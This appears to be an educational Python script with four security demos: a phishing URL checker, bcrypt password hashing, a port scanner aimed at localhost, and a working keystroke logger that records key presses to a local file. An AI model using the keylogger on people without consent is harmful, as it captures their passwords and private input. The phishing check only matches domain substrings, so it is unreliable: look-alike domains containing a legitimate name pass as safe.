# ===== 1. PHISHING URL DETECTOR =====
import requests
from urllib.parse import urlparse

def is_suspicious(url):
    """Check if a URL mimics a phishing attempt (educational use only)."""
    if not url.startswith('https://'):
        return True  # HTTP is insecure
    
    domain = urlparse(url).netloc.lower()
    legit_domains = ["facebook.com", "m.facebook.com", "login.facebook.com"]
    
    if not any(d in domain for d in legit_domains):
        return True  # Domain doesn't match legit sites
    
    return False

# Test
print("\n=== Phishing Detector ===")
test_url = "https://faceb00k-login.com"  # Fake URL
print(f"URL '{test_url}' is suspicious?" , is_suspicious(test_url))


# ===== 2. SECURE PASSWORD HASHING =====
import bcrypt

def hash_password(password):
    """Hash a password safely (never store plaintext!)."""
    salt = bcrypt.gensalt()
    return bcrypt.hashpw(password.encode(), salt)

def verify_password(input_password, stored_hash):
    """Check if a password matches the stored hash."""
    return bcrypt.checkpw(input_password.encode(), stored_hash)

# Test
print("\n=== Password Hashing ===")
user_password = "SecurePass123"
hashed = hash_password(user_password)
print(f"Stored Hash: {hashed.decode()}")
print("Password 'WrongPass' valid?", verify_password("WrongPass", hashed))


# ===== 3. KEYSTROKE LOGGER SIMULATION (AWARENESS ONLY) =====
# WARNING: Only for educational labs with consent!
import keyboard
from datetime import datetime

def log_keystrokes(key):
    """Simulate a keylogger (ethical use only!)."""
    with open("keystroke_log.txt", "a") as f:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        f.write(f"{timestamp} - Key pressed: {key.name}\n")

# Uncomment to test (Press ESC to stop)
# print("\n=== Keystroke Logger (Press ESC to stop) ===")
# keyboard.on_press(log_keystrokes)
# keyboard.wait('esc')


# ===== 4. PORT SCANNER =====
import socket

def scan_port(ip, port):
    """Check if a port is open (for network security testing)."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((ip, port))
        sock.close()
        return result == 0
    except:
        return False

# Test
print("\n=== Port Scanner ===")
target_ip = "127.0.0.1"  # Localhost
print(f"Scanning ports 1-50 on {target_ip}...")
for port in range(1, 51):
    if scan_port(target_ip, port):
        print(f"Port {port}: OPEN")


# === END ===
print("\n=== DEMO COMPLETE ===")
